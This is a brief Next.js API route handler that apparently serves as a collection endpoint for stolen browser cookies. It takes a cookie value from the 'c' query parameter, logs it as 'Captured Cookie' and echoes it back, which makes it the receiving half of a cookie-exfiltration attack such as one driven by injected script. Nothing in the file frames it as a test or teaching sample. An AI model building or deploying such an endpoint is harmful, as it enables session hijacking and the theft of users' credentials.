import { NextResponse } from "next/server";

export async function GET(request: Request) {
  const { searchParams } = new URL(request.url);
  const cookie = searchParams.get("c");
  console.log("Captured Cookie:", cookie);
  return NextResponse.json({ status: "success", captured: cookie });
}
